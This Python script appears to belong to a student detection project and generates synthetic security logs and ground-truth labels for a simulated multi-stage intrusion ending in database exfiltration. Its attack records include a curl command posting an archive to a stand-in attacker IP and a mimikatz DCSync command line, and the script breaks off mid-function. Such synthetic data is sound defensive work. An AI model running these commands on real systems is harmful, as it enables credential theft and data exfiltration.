#!/usr/bin/env python3
"""
CyberTrace AI — Deterministic Synthetic Dataset Generator
Generates multi-source synthetic security logs for the 8-host APT demonstration.

Uses Python Standard Library only.
Fixed seed ensures 100% deterministic output and identical SHA-256 checksums across runs.
"""

import csv
import hashlib
import json
import os
import random
from datetime import datetime, timedelta
from pathlib import Path

# Fix random seed for exact reproducibility
SEED = 20261011
random.seed(SEED)

# Determine project root from script location
SCRIPT_DIR = Path(__file__).resolve().parent
DATASETS_DIR = SCRIPT_DIR.parent
PROJECT_ROOT = DATASETS_DIR.parent

PREPARED_DIR = DATASETS_DIR / "prepared" / "synthetic"
METADATA_DIR = DATASETS_DIR / "metadata"
RAW_DIR = DATASETS_DIR / "raw"

# Asset Definitions (matching src/data/mockData.js exactly)
ASSETS = {
    "ATTACKER": {"id": "Attacker", "ip": "198.51.100.45", "role": "External C2 / Adversary"},
    "PC01": {"id": "PC-01", "ip": "10.0.1.15", "role": "HR Workstation / Client Endpoint"},
    "PC02": {"id": "PC-02", "ip": "10.0.1.28", "role": "Finance Workstation / Pivot Endpoint"},
    "SERVER01": {"id": "SERVER-01", "ip": "10.0.2.5", "role": "Domain Controller / Core Server"},
    "DATABASE": {"id": "DATABASE", "ip": "10.0.3.100", "role": "Production Database / Crown Jewel"},
    "EDGE_FW": {"id": "EDGE-FW-01", "ip": "192.168.1.1", "role": "Perimeter Next-Gen Firewall"},
    "MAIL_GW": {"id": "MAIL-GW-01", "ip": "10.0.0.10", "role": "Inbound Email Security Gateway"},
    "JUMPBOX": {"id": "JUMPBOX-DEV", "ip": "10.0.1.99", "role": "Dev Jumpbox / Admin Staging"},
}

START_TIME = datetime.fromisoformat("2026-10-11T00:30:00+00:00")


def format_iso(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with open(path, "rb") as f:
        while chunk := f.read(65536):
            h.update(chunk)
    return h.hexdigest()


def generate_siem_csv(dest_path: Path) -> int:
    """
    Generate SIEM CSV records: ~120 records spanning normal activity and APT attack chain.
    """
    records = []
    t = START_TIME

    # 1. Baseline normal activity (EVT-SIEM-001 to 040)
    for i in range(1, 41):
        t += timedelta(seconds=random.randint(20, 80))
        user, host, ip = random.choice([
            ("jdoe", "PC-01", "10.0.1.15"),
            ("mfinch", "PC-02", "10.0.1.28"),
            ("secadmin", "JUMPBOX-DEV", "10.0.1.99"),
        ])
        dest_ip = random.choice(["10.0.0.10", "10.0.2.5", "192.168.1.1", "1.1.1.1", "8.8.8.8"])
        port = random.choice([53, 80, 443, 8080, 123])
        protocol = "DNS" if port == 53 else ("NTP" if port == 123 else "HTTPS")
        event_type = random.choice(["DNS_Query", "Web_Access", "NTP_Sync", "User_Auth_Success"])
        action = "ALLOW" if event_type != "User_Auth_Success" else "LOGON"
        records.append({
            "timestamp": format_iso(t),
            "event_id": f"SIEM-B-{i:03d}",
            "source_ip": ip,
            "dest_ip": dest_ip,
            "source_port": str(random.randint(49152, 65530)),
            "dest_port": str(port),
            "protocol": protocol,
            "event_type": event_type,
            "severity": "LOW",
            "asset_id": host,
            "user": user,
            "action": action,
            "details": f"Routine business activity: {event_type} to {dest_ip}:{port}",
        })

    # 2. Attack Phase 0: Phishing Delivery (01:05:00 UTC)
    t = datetime.fromisoformat("2026-10-11T01:05:10+00:00")
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-001",
        "source_ip": ASSETS["ATTACKER"]["ip"],
        "dest_ip": ASSETS["MAIL_GW"]["ip"],
        "source_port": "41288",
        "dest_port": "25",
        "protocol": "SMTP",
        "event_type": "Mail_Inbound",
        "severity": "MEDIUM",
        "asset_id": "MAIL-GW-01",
        "user": "billing@partner-invoice.org",
        "action": "RELAY",
        "details": "Inbound SMTP message with attachment INVOICE_OCT2026.pdf.exe recipient jdoe@enterprise.local",
    })

    # 3. Failed password spray attempt on PC-01 before compromise (01:11:00 UTC)
    for i in range(1, 6):
        t += timedelta(seconds=12)
        records.append({
            "timestamp": format_iso(t),
            "event_id": f"SIEM-A-{i+1:03d}",
            "source_ip": "198.51.100.99",
            "dest_ip": ASSETS["PC01"]["ip"],
            "source_port": str(50100 + i),
            "dest_port": "3389",
            "protocol": "RDP",
            "event_type": "Logon_Failure",
            "severity": "MEDIUM",
            "asset_id": "PC-01",
            "user": "jdoe",
            "action": "AUTH_FAILED",
            "details": f"Failed authentication attempt #{i}: STATUS_LOGON_FAILURE",
        })

    # 4. Attack Phase 1: Macro Execution & C2 Reverse Shell (01:14:02 UTC)
    t = datetime.fromisoformat("2026-10-11T01:14:02+00:00")
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-007",
        "source_ip": ASSETS["PC01"]["ip"],
        "dest_ip": ASSETS["ATTACKER"]["ip"],
        "source_port": "51230",
        "dest_port": "443",
        "protocol": "HTTPS",
        "event_type": "Process_Create",
        "severity": "CRITICAL",
        "asset_id": "PC-01",
        "user": "jdoe",
        "action": "EXECUTE",
        "details": "powershell.exe spawned with hidden window and base64 encoded payload",
    })

    t += timedelta(seconds=15)
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-008",
        "source_ip": ASSETS["PC01"]["ip"],
        "dest_ip": ASSETS["ATTACKER"]["ip"],
        "source_port": "51234",
        "dest_port": "443",
        "protocol": "HTTPS",
        "event_type": "Network_Beacon",
        "severity": "HIGH",
        "asset_id": "PC-01",
        "user": "jdoe",
        "action": "ALLOW",
        "details": "Outbound persistent HTTPS C2 channel established with 198.51.100.45",
    })

    # 5. Interleaved background traffic
    for i in range(41, 65):
        t += timedelta(seconds=random.randint(15, 45))
        records.append({
            "timestamp": format_iso(t),
            "event_id": f"SIEM-B-{i:03d}",
            "source_ip": "10.0.1.99",
            "dest_ip": "10.0.2.5",
            "source_port": str(random.randint(50000, 60000)),
            "dest_port": "389",
            "protocol": "LDAP",
            "event_type": "LDAP_Query",
            "severity": "LOW",
            "asset_id": "JUMPBOX-DEV",
            "user": "secadmin",
            "action": "SEARCH",
            "details": "Active Directory health check query",
        })

    # 6. Attack Phase 2: Credential Dumping on PC-01 (01:29:10 UTC)
    t = datetime.fromisoformat("2026-10-11T01:29:10+00:00")
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-009",
        "source_ip": ASSETS["PC01"]["ip"],
        "dest_ip": ASSETS["PC01"]["ip"],
        "source_port": "0",
        "dest_port": "0",
        "protocol": "LOCAL",
        "event_type": "LSASS_Access",
        "severity": "CRITICAL",
        "asset_id": "PC-01",
        "user": "SYSTEM",
        "action": "SUSPICIOUS",
        "details": "svchost_fake.exe requested PROCESS_VM_READ access to lsass.exe memory",
    })

    # 7. Attack Phase 3: Lateral Movement to PC-02 via Pass-the-Hash (01:38:40 UTC)
    t = datetime.fromisoformat("2026-10-11T01:38:40+00:00")
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-010",
        "source_ip": ASSETS["PC01"]["ip"],
        "dest_ip": ASSETS["PC02"]["ip"],
        "source_port": "52184",
        "dest_port": "445",
        "protocol": "SMB",
        "event_type": "Logon_Type_3",
        "severity": "HIGH",
        "asset_id": "PC-02",
        "user": "Administrator",
        "action": "AUTHENTICATE",
        "details": "Network logon using NTLM hash originating from PC-01 (10.0.1.15)",
    })

    t += timedelta(seconds=20)
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-011",
        "source_ip": ASSETS["PC01"]["ip"],
        "dest_ip": ASSETS["PC02"]["ip"],
        "source_port": "52185",
        "dest_port": "445",
        "protocol": "SMB",
        "event_type": "Remote_Service_Install",
        "severity": "CRITICAL",
        "asset_id": "PC-02",
        "user": "Administrator",
        "action": "CREATE_SERVICE",
        "details": "PsExec service PSEXESVC installed on PC-02",
    })

    # 8. Interleaved background traffic
    for i in range(65, 85):
        t += timedelta(seconds=random.randint(20, 60))
        records.append({
            "timestamp": format_iso(t),
            "event_id": f"SIEM-B-{i:03d}",
            "source_ip": "10.0.1.28",
            "dest_ip": "10.0.2.5",
            "source_port": str(random.randint(51000, 58000)),
            "dest_port": "88",
            "protocol": "Kerberos",
            "event_type": "TGS_Request",
            "severity": "LOW",
            "asset_id": "PC-02",
            "user": "mfinch",
            "action": "TICKET_GRANT",
            "details": "Routine Kerberos ticket grant for CIFS share",
        })

    # 9. Attack Phase 4: Pivot to Domain Controller SERVER-01 via WinRM (02:05:12 UTC)
    t = datetime.fromisoformat("2026-10-11T02:05:12+00:00")
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-012",
        "source_ip": ASSETS["PC02"]["ip"],
        "dest_ip": ASSETS["SERVER01"]["ip"],
        "source_port": "5985",
        "dest_port": "5985",
        "protocol": "WinRM",
        "event_type": "Remote_Exec",
        "severity": "CRITICAL",
        "asset_id": "SERVER-01",
        "user": "svc_backup",
        "action": "ELEVATE",
        "details": "wmic process call create invoked via WinRM session from PC-02",
    })

    # 10. Attack Phase 5: DCSync Credential Theft on SERVER-01 (02:18:04 UTC)
    t = datetime.fromisoformat("2026-10-11T02:18:04+00:00")
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-013",
        "source_ip": ASSETS["SERVER01"]["ip"],
        "dest_ip": ASSETS["SERVER01"]["ip"],
        "source_port": "0",
        "dest_port": "0",
        "protocol": "RPC",
        "event_type": "DCSync_Query",
        "severity": "CRITICAL",
        "asset_id": "SERVER-01",
        "user": "SYSTEM",
        "action": "EXPLOIT",
        "details": "Directory replication DS-Get-Changes request issued without domain controller context",
    })

    # 11. Attack Phase 6: Production Database Bulk Extraction (02:22:30 UTC)
    t = datetime.fromisoformat("2026-10-11T02:22:30+00:00")
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-014",
        "source_ip": ASSETS["SERVER01"]["ip"],
        "dest_ip": ASSETS["DATABASE"]["ip"],
        "source_port": "54100",
        "dest_port": "1433",
        "protocol": "TDS",
        "event_type": "DB_Bulk_Select",
        "severity": "HIGH",
        "asset_id": "DATABASE",
        "user": "db_owner",
        "action": "QUERY",
        "details": "SELECT * FROM customer_pii; SELECT * FROM credit_cards",
    })

    # 12. Attack Phase 7: Data Exfiltration Egress Burst (02:33:45 UTC)
    t = datetime.fromisoformat("2026-10-11T02:33:45+00:00")
    records.append({
        "timestamp": format_iso(t),
        "event_id": "SIEM-A-015",
        "source_ip": ASSETS["DATABASE"]["ip"],
        "dest_ip": ASSETS["ATTACKER"]["ip"],
        "source_port": "49812",
        "dest_port": "443",
        "protocol": "TLS",
        "event_type": "Data_Exfiltration",
        "severity": "CRITICAL",
        "asset_id": "DATABASE",
        "user": "postgres",
        "action": "BURST_SEND",
        "details": "4.8GB outbound egress burst directed to external IP 198.51.100.45",
    })

    # 13. Concluding baseline activity (up to ~125 records)
    for i in range(85, 126):
        t += timedelta(seconds=random.randint(15, 60))
        records.append({
            "timestamp": format_iso(t),
            "event_id": f"SIEM-B-{i:03d}",
            "source_ip": "10.0.1.15",
            "dest_ip": "192.168.1.1",
            "source_port": str(random.randint(52000, 64000)),
            "dest_port": "443",
            "protocol": "HTTPS",
            "event_type": "Web_Access",
            "severity": "LOW",
            "asset_id": "PC-01",
            "user": "jdoe",
            "action": "ALLOW",
            "details": "Routine corporate intranet portal access",
        })

    # Sort records chronologically
    records.sort(key=lambda x: x["timestamp"])

    # Write CSV
    fieldnames = [
        "timestamp", "event_id", "source_ip", "dest_ip", "source_port",
        "dest_port", "protocol", "event_type", "severity", "asset_id",
        "user", "action", "details"
    ]
    with open(dest_path, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=fieldnames)
        writer.writeheader()
        writer.writerows(records)

    return len(records)


def generate_edr_json(dest_path: Path) -> int:
    """
    Generate Windows/Endpoint EDR NDJSON records: ~110 records.
    One JSON object per line.
    """
    records = []
    t = START_TIME

    # Baseline EDR process events
    for i in range(1, 71):
        t += timedelta(seconds=random.randint(30, 90))
        host, ip, user = random.choice([
            ("PC-01", "10.0.1.15", "jdoe"),
            ("PC-02", "10.0.1.28", "mfinch"),
            ("SERVER-01", "10.0.2.5", "SYSTEM"),
            ("JUMPBOX-DEV", "10.0.1.99", "secadmin"),
        ])
        proc, pproc = random.choice([
            ("chrome.exe", "explorer.exe"),
            ("teams.exe", "explorer.exe"),
            ("svchost.exe", "services.exe"),
            ("conhost.exe", "csrss.exe"),
            ("SearchIndexer.exe", "services.exe"),
        ])
        pid = random.randint(1000, 9000)
        records.append({
            "timestamp": format_iso(t),
            "event_id": f"EDR-B-{i:03d}",
            "asset_id": host,
            "host_ip": ip,
            "user": user,
            "event_type": "Process_Create",
            "severity": "LOW",
            "process_name": proc,
            "process_id": pid,
            "parent_process": pproc,
            "command_line": f"C:\\Windows\\System32\\{proc} /normal",
            "action": "ALLOW",
            "details": f"Routine system process execution on {host}",
        })

    # Attack EDR Sequence
    attack_edr = [
        {
            "timestamp": "2026-10-11T01:14:02Z",
            "event_id": "EDR-A-001",
            "asset_id": "PC-01",
            "host_ip": "10.0.1.15",
            "user": "jdoe",
            "event_type": "Process_Create",
            "severity": "CRITICAL",
            "process_name": "powershell.exe",
            "process_id": 4892,
            "parent_process": "OUTLOOK.EXE",
            "command_line": "powershell.exe -w hidden -enc aQBlAHgA...",
            "action": "EXECUTE",
            "details": "PowerShell spawned directly by email client; initiated outbound connection to 198.51.100.45",
        },
        {
            "timestamp": "2026-10-11T01:16:35Z",
            "event_id": "EDR-A-002",
            "asset_id": "PC-01",
            "host_ip": "10.0.1.15",
            "user": "jdoe",
            "event_type": "File_Write",
            "severity": "HIGH",
            "process_name": "powershell.exe",
            "process_id": 4892,
            "parent_process": "OUTLOOK.EXE",
            "command_line": "powershell.exe",
            "action": "WRITE",
            "details": "Dropped staging payload C:\\Users\\jdoe\\AppData\\Local\\Temp\\svc_updater.exe",
        },
        {
            "timestamp": "2026-10-11T01:29:10Z",
            "event_id": "EDR-A-003",
            "asset_id": "PC-01",
            "host_ip": "10.0.1.15",
            "user": "SYSTEM",
            "event_type": "Handle_Access",
            "severity": "CRITICAL",
            "process_name": "svchost_fake.exe",
            "process_id": 5104,
            "parent_process": "powershell.exe",
            "command_line": "C:\\Windows\\Temp\\svchost_fake.exe -dump",
            "action": "OPEN_PROCESS",
            "details": "Opened handle to lsass.exe with PROCESS_VM_READ | PROCESS_QUERY_INFORMATION rights",
        },
        {
            "timestamp": "2026-10-11T01:38:40Z",
            "event_id": "EDR-A-004",
            "asset_id": "PC-02",
            "host_ip": "10.0.1.28",
            "user": "Administrator",
            "event_type": "Network_Logon",
            "severity": "HIGH",
            "process_name": "lsass.exe",
            "process_id": 712,
            "parent_process": "wininit.exe",
            "command_line": "C:\\Windows\\System32\\lsass.exe",
            "action": "AUTHENTICATE",
            "details": "Logon Type 3 via NTLM auth from 10.0.1.15 (PC-01); elevated token created",
        },
        {
            "timestamp": "2026-10-11T01:39:15Z",
            "event_id": "EDR-A-005",
            "asset_id": "PC-02",
            "host_ip": "10.0.1.28",
            "user": "Administrator",
            "event_type": "Service_Install",
            "severity": "CRITICAL",
            "process_name": "services.exe",
            "process_id": 680,
            "parent_process": "wininit.exe",
            "command_line": "C:\\Windows\\System32\\services.exe",
            "action": "REGISTER_SERVICE",
            "details": "Service PSEXESVC created pointing to C:\\Windows\\PSEXESVC.exe",
        },
        {
            "timestamp": "2026-10-11T02:05:12Z",
            "event_id": "EDR-A-006",
            "asset_id": "SERVER-01",
            "host_ip": "10.0.2.5",
            "user": "svc_backup",
            "event_type": "Process_Create",
            "severity": "CRITICAL",
            "process_name": "wsmprovhost.exe",
            "process_id": 6210,
            "parent_process": "svchost.exe",
            "command_line": "C:\\Windows\\System32\\wsmprovhost.exe -Embedding",
            "action": "REMOTE_EXEC",
            "details": "WinRM session activated from PC-02 (10.0.1.28); remote cmd.exe spawned",
        },
        {
            "timestamp": "2026-10-11T02:18:04Z",
            "event_id": "EDR-A-007",
            "asset_id": "SERVER-01",
            "host_ip": "10.0.2.5",
            "user": "SYSTEM",
            "event_type": "DCSync_Execution",
            "severity": "CRITICAL",
            "process_name": "mimikatz_stub.exe",
            "process_id": 8412,
            "parent_process": "wsmprovhost.exe",
            "command_line": "mimikatz_stub.exe lsadump::dcsync /domain:enterprise.local /user:krbtgt",
            "action": "REPLICATE_SECRETS",
            "details": "Replication rights invoked to synchronize password hashes across domain",
        },
        {
            "timestamp": "2026-10-11T02:22:30Z",
            "event_id": "EDR-A-008",
            "asset_id": "DATABASE",
            "host_ip": "10.0.3.100",
            "user": "db_owner",
            "event_type": "Process_Create",
            "severity": "HIGH",
            "process_name": "sqlservr.exe",
            "process_id": 2400,
            "parent_process": "services.exe",
            "command_line": "C:\\Program Files\\Microsoft SQL Server\\sqlservr.exe",
            "action": "QUERY_EXECUTE",
            "details": "Bulk data query executed from SERVER-01 session targeting customer_pii",
        },
        {
            "timestamp": "2026-10-11T02:33:45Z",
            "event_id": "EDR-A-009",
            "asset_id": "DATABASE",
            "host_ip": "10.0.3.100",
            "user": "postgres",
            "event_type": "Network_Egress",
            "severity": "CRITICAL",
            "process_name": "curl.exe",
            "process_id": 9180,
            "parent_process": "sqlservr.exe",
            "command_line": "curl -X POST https://198.51.100.45/drop -d @backup.cab",
            "action": "EXFILTRATE",
            "details": "4.8GB compressed backup archive transmitted to 198.51.100.45",
        },
    ]
    records.extend(attack_edr)

    # Additional background events to reach ~115 records
    t = datetime.fromisoformat("2026-10-11T02:35:00+00:00")
    for i in range(71, 105):
        t += timedelta(seconds=random.randint(20, 60))
        records.append({
            "timestamp": format_iso(t),
            "event_id": f"EDR-B-{i:03d}",
            "asset_id": "JUMPBOX-DEV",
            "host_ip": "10.0.1.99",
            "user": "secadmin",
            "event_type": "Process_Create",
            "severity": "LOW",
            "process_name": "powershell.exe",
            "process_id": random.randint(3000, 7000),
            "parent_process": "cmd.exe",
            "command_line": "powershell.exe -Command Get-Service",
            "action": "AUDIT",
            "details": "Routine administrative service query",
        })

    records.sort(key=lambda x: x["timestamp"])

    # Write as NDJSON (one JSON object per line)
    with open(dest_path, "w", encoding="utf-8") as f:
        for r in records:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")

    return len(records)


def generate_syslog(dest_path: Path) -> int:
    """
    Generate RFC 5424 / RFC 3164 SYSLOG lines: ~110 records.
    Emitted by EDGE-FW-01, MAIL-GW-01, and SERVER-01.
    """
    lines = []
    t = START_TIME

    # Normal baseline firewall & mail gateway traffic
    for i in range(1, 75):
        t += timedelta(seconds=random.randint(25, 75))
        if i % 3 == 0:
            # Mail gateway clean event
            lines.append((
                t,
                f"<86>1 {format_iso(t)} MAIL-GW-01 postfix/smtpd[2814] - - "
                f"client=mail-out.google.com[209.85.220.41] message-id=<msg-{i:04d}@domain.com> "
                f"from=<sender{i}@partner.com> to=<staff@enterprise.local> status=sent (250 Message accepted) EVT=SYSLOG-B-{i:03d}"
            ))
        else:
            # Perimeter firewall allow/deny
            src = random.choice(["10.0.1.15", "10.0.1.28", "10.0.2.5", "10.0.1.99"])
            dst = random.choice(["1.1.1.1", "8.8.8.8", "192.168.1.50", "142.250.190.46"])
            proto = random.choice(["TCP", "UDP"])
            port = random.choice([53, 80, 443, 123])
            action = "ACCEPT" if port in (53, 443, 123) else "DROP"
            lines.append((
                t,
                f"<134>1 {format_iso(t)} EDGE-FW-01 kernel: [FIREWALL] "
                f"ACTION={action} PROTO={proto} SRC={src} DST={dst} SPT={random.randint(49000, 65000)} DPT={port} "
                f"LEN=64 TTL=64 EVT=SYSLOG-B-{i:03d}"
            ))

    # Attack Sequence Syslog Lines
    attack_syslogs = [
        # Phishing email delivery
        (
            datetime.fromisoformat("2026-10-11T01:05:00+00:00"),
            "<85>1 2026-10-11T01:05:00Z MAIL-GW-01 postfix/cleanup[2814] - - "
            "warning: inbound message from billing@partner-invoice.org containing executable attachment INVOICE_OCT2026.pdf.exe recipient=jdoe@enterprise.local EVT=SYSLOG-A-001"
        ),
        (
            datetime.fromisoformat("2026-10-11T01:10:15+00:00"),
            "<86>1 2026-10-11T01:10:15Z MAIL-GW-01 dovecot[1902] - - "
            "imap-login: Login: user=<jdoe>, method=PLAIN, rip=10.0.1.15, lip=10.0.0.10, mbox=INBOX, TLS EVT=SYSLOG-A-002"
        ),
        # Outbound C2 connection through firewall
        (
            datetime.fromisoformat("2026-10-11T01:14:02Z"),
            "<134>1 2026-10-11T01:14:02Z EDGE-FW-01 kernel: [FIREWALL_ALERT] "
            "ACTION=ACCEPT PROTO=TCP SRC=10.0.1.15 DST=198.51.100.45 SPT=51230 DPT=443 FLAGS=SYN-ACK THREAT=Potential_C2 EVT=SYSLOG-A-003"
        ),
        # Lateral movement SMB probe detected
        (
            datetime.fromisoformat("2026-10-11T01:38:40Z"),
            "<134>1 2026-10-11T01:38:40Z EDGE-FW-01 kernel: [INTERNAL_TRAFFIC] "
            "ACTION=ACCEPT PROTO=TCP SRC=10.0.1.15 DST=10.0.1.28 SPT=52184 DPT=445 SMB_V2_AUTH USER=Administrator EVT=SYSLOG-A-004"
        ),
        # WinRM connection to DC
        (
            datetime.fromisoformat("2026-10-11T02:05:12Z"),
            "<134>1 2026-10-11T02:05:12Z EDGE-FW-01 kernel: [DC_PROTECT] "
            "ACTION=ACCEPT PROTO=TCP SRC=10.0.1.28 DST=10.0.2.5 SPT=5985 DPT=5985 WINRM_SESSION EVT=SYSLOG-A-005"
        ),
        # DCSync alert
        (
            datetime.fromisoformat("2026-10-11T02:18:04Z"),
            "<131>1 2026-10-11T02:18:04Z SERVER-01 Microsoft-Windows-Security-Auditing[4662] - - "
            "An operation was performed on an object: ObjectServer=DS ObjectType=domainDNS AccessMask=0x100 Properties=Replicating Directory Changes In Filter EVT=SYSLOG-A-006"
        ),
        # Database query logged by DB syslog
        (
            datetime.fromisoformat("2026-10-11T02:22:30Z"),
            "<134>1 2026-10-11T02:22:30Z DATABASE mssql-audit[1433] - - "
            "AUDIT_SUCCESS: session_id=58 login_name=db_owner client_ip=10.0.2.5 statement=SELECT * FROM customer_pii EVT=SYSLOG-A-007"
        ),
        # Egress burst exfiltration alert
        (
            datetime.fromisoformat("2026-10-11T02:33:45Z"),
            "<131>1 2026-10-11T02:33:45Z EDGE-FW-01 kernel: [EXFIL_ALERT] "
            "ACTION=ACCEPT PROTO=TCP SRC=10.0.3.100 DST=198.51.100.45 SPT=49812 DPT=443 BYTES=5153960755 DURATION=48s RULE=High_Volume_Egress EVT=SYSLOG-A-008"
        ),
    ]
    lines.extend(attack_syslogs)

    # Post-attack baseline activity
    t = datetime.fromisoformat("2026-10-11T02:35:00+00:00")
    for i in range(75, 102):
        t += timedelta(seconds=random.randint(25, 60))
        lines.append((
            t,
            f"<134>1 {format_iso(t)} EDGE-FW-01 kernel: [FIREWALL] "
            f"ACTION=DROP PROTO=TCP SRC=203.0.113.88 DST=192.168.1.1 SPT={random.randint(30000, 60000)} DPT=22 "
            f"REASON=PORT_SCAN_BLOCKED EVT=SYSLOG-B-{i:03d}"
        ))

    # Sort chronologically
    lines.sort(key=lambda x: x[0])

    # Write SYSLOG lines
    with open(dest_path, "w", encoding="utf-8") as f:
        for _, l in lines:
            f.write(l + "\n")

    return len(lines)


def generate_ground_truth_metadata(dest_path: Path):
    """Generate ground_truth_paths.json describing the multi-hop attack chain."""
    ground_truth = {
        "scenario_id": "APT-STYLE-SIM-01",
        "scenario_title": "Multi-Stage Simulated Intrusion: Spearphish to Database Exfiltration",
        "demonstration_scope": "Undergraduate BTech EDI Project Proof-of-Concept",
        "nature": "Deterministic Synthetic Cybersecurity Simulation",
        "target_assets_count": 8,
        "attack_sequence": [
            {
                "hop": 1,
                "phase": "Initial Access & Execution",
                "source_entity": {
                    "id": ASSETS["ATTACKER"]["id"],
                    "ip": ASSETS["ATTACKER"]["ip"],
                    "type": "External Threat"
                },
                "intermediate_gateway": {
                    "id": ASSETS["MAIL_GW"]["id"],
                    "ip": ASSETS["MAIL_GW"]["ip"],
                    "type": "Mail Server"
                },
                "destination_entity": {
                    "id": ASSETS["PC01"]["id"],
                    "ip": ASSETS["PC01"]["ip"],
                    "type": "Workstation (HR)"
                },
                "compromised_account": "jdoe",
                "protocol": "SMTP / HTTPS Reverse Shell",
                "timestamp_window": "2026-10-11T01:05:00Z - 2026-10-11T01:16:35Z",
                "mitre_techniques": ["T1566.001 (Spearphishing Attachment)", "T1059.001 (PowerShell)"],
                "traceable_event_ids": {
                    "siem": ["SIEM-A-001", "SIEM-A-007", "SIEM-A-008"],
                    "edr": ["EDR-A-001", "EDR-A-002"],
                    "syslog": ["SYSLOG-A-001", "SYSLOG-A-002", "SYSLOG-A-003"]
                },
                "transition_rationale": "Adversary sends lure attachment INVOICE_OCT2026.pdf.exe to jdoe. Execution spawns hidden PowerShell establishing outbound C2 socket to 198.51.100.45:443."
            },
            {
                "hop": 2,
                "phase": "Credential Dumping & Lateral Movement",
                "source_entity": {
                    "id": ASSETS["PC01"]["id"],
                    "ip": ASSETS["PC01"]["ip"],
                    "type": "Workstation (HR)"
                },
                "destination_entity": {
                    "id": ASSETS["PC02"]["id"],
                    "ip": ASSETS["PC02"]["ip"],
                    "type": "Workstation (Finance)"
                },
                "compromised_account": "Administrator",
                "protocol": "SMB (Port 445)",
                "timestamp_window": "2026-10-11T01:29:10Z - 2026-10-11T01:39:15Z",
                "mitre_techniques": ["T1003.001 (LSASS Memory)", "T1550.002 (Pass the Hash)"],
                "traceable_event_ids": {
                    "siem": ["SIEM-A-009", "SIEM-A-010", "SIEM-A-011"],
                    "edr": ["EDR-A-003", "EDR-A-004", "EDR-A-005"],
                    "syslog": ["SYSLOG-A-004"]
                },
                "transition_rationale": "Attacker extracts cached local administrator NTLM hash from lsass.exe on PC-01, reusing it across the subnet to authenticate to PC-02 via Logon Type 3 and install PSEXESVC."
            },
            {
                "hop": 3,
                "phase": "Privilege Escalation & Domain Dominance",
                "source_entity": {
                    "id": ASSETS["PC02"]["id"],
                    "ip": ASSETS["PC02"]["ip"],
                    "type": "Workstation (Finance)"
                },
                "destination_entity": {
                    "id": ASSETS["SERVER01"]["id"],
                    "ip": ASSETS["SERVER01"]["ip"],
                    "type": "Domain Controller / Core Server"
                },
                "compromised_account": "svc_backup -> SYSTEM",
                "protocol": "WinRM (Port 5985) / RPC",
                "timestamp_window": "2026-10-11T02:05:12Z - 2026-10-11T02:18:04Z",
                "mitre_techniques": ["T1021.006 (Windows Remote Management)", "T1003.006 (DCSync)"],
                "traceable_event_ids": {
                    "siem": ["SIEM-A-012", "SIEM-A-013"],
                    "edr": ["EDR-A-006", "EDR-A-007"],
                    "syslog": ["SYSLOG-A-005", "SYSLOG-A-006"]
                },
                "transition_rationale": "Attacker leverages svc_backup privileges on PC-02 to open remote WinRM session on Domain Controller SERVER-01, then invokes DCSync replication rights to harvest enterprise domain credentials."
            },
            {
                "hop": 4,
                "phase": "Crown Jewel Access & Data Exfiltration",
                "source_entity": {
                    "id": ASSETS["SERVER01"]["id"],
                    "ip": ASSETS["SERVER01"]["ip"],
                    "type": "Domain Controller / Core Server"
                },
                "intermediate_target": {
                    "id": ASSETS["DATABASE"]["id"],
                    "ip": ASSETS["DATABASE"]["ip"],
                    "type": "Database Cluster"
                },
                "destination_entity": {
                    "id": ASSETS["ATTACKER"]["id"],
                    "ip": ASSETS["ATTACKER"]["ip"],
                    "type": "External Threat"
                },
                "compromised_account": "db_owner / postgres",
                "protocol": "TDS (Port 1433) -> TLS (Port 443)",
                "timestamp_window": "2026-10-11T02:22:30Z - 2026-10-11T02:33:45Z",
                "mitre_techniques": ["T1005 (Data from Local System)", "T1048.003 (Exfiltration Over Alternative Protocol)"],
                "traceable_event_ids": {
                    "siem": ["SIEM-A-014", "SIEM-A-015"],
                    "edr": ["EDR-A-008", "EDR-A-009"],
                    "syslog": ["SYSLOG-A-007", "SYSLOG-A-008"]
                },
                "transition_rationale": "With domain credentials, attacker logs into DATABASE-PROD, dumps customer_pii table, compresses archive into backup.cab, and triggers high-bandwidth 4.8GB outbound burst to external dropzone 198.51.100.45."
            }
        ]
    }
    with open(dest_path, "w", encoding="utf-8") as f:
        json.dump(ground_truth, f, indent=2)


def generate_manifest(dest_path: Path, files_meta: list):
    """Generate synthetic_dataset_manifest.json with record counts and SHA-256 hashes."""
    manifest = {
        "dataset_name": "CyberTrace AI Synthetic APT Demonstration Dataset",
        "dataset_id": "CYBERTRACE-SYNTH-APT-01",
        "dataset_type": "Synthetic (Deterministic)",
        "generation_timestamp": datetime.now().isoformat() + "Z",
        "seed": SEED,
        "fictional_data_declaration": (
            "NOTICE: All records, IP addresses, entity names, user credentials, and event sequences "
            "in this dataset are entirely fictional. They were deterministically synthesized to model "
            "an APT-style multi-hop lateral movement incident for academic evaluation. They do NOT "
            "represent real-world telemetry or operational security evidence."
        ),
        "files": files_meta
    }
    with open(dest_path, "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)


def main():
    print("=" * 60)
    print("CyberTrace AI — Synthetic Dataset Generation")
    print("=" * 60)

    # 1. Ensure directory hierarchy
    for d in [
        DATASETS_DIR / "raw" / "lanl",
        DATASETS_DIR / "raw" / "cicids2017",
        DATASETS_DIR / "prepared" / "synthetic",
        DATASETS_DIR / "prepared" / "lanl",
        DATASETS_DIR / "prepared" / "cicids2017",
        DATASETS_DIR / "metadata",
        DATASETS_DIR / "tools",
    ]:
        d.mkdir(parents=True, exist_ok=True)
        print(f"Directory confirmed: {d}")

    # 2. File paths
    csv_file = PREPARED_DIR / "scenario_apt_style_siem.csv"
    edr_file = PREPARED_DIR / "scenario_apt_style_edr.json"
    syslog_file = PREPARED_DIR / "scenario_apt_style_syslog.log"
    gt_file = METADATA_DIR / "ground_truth_paths.json"
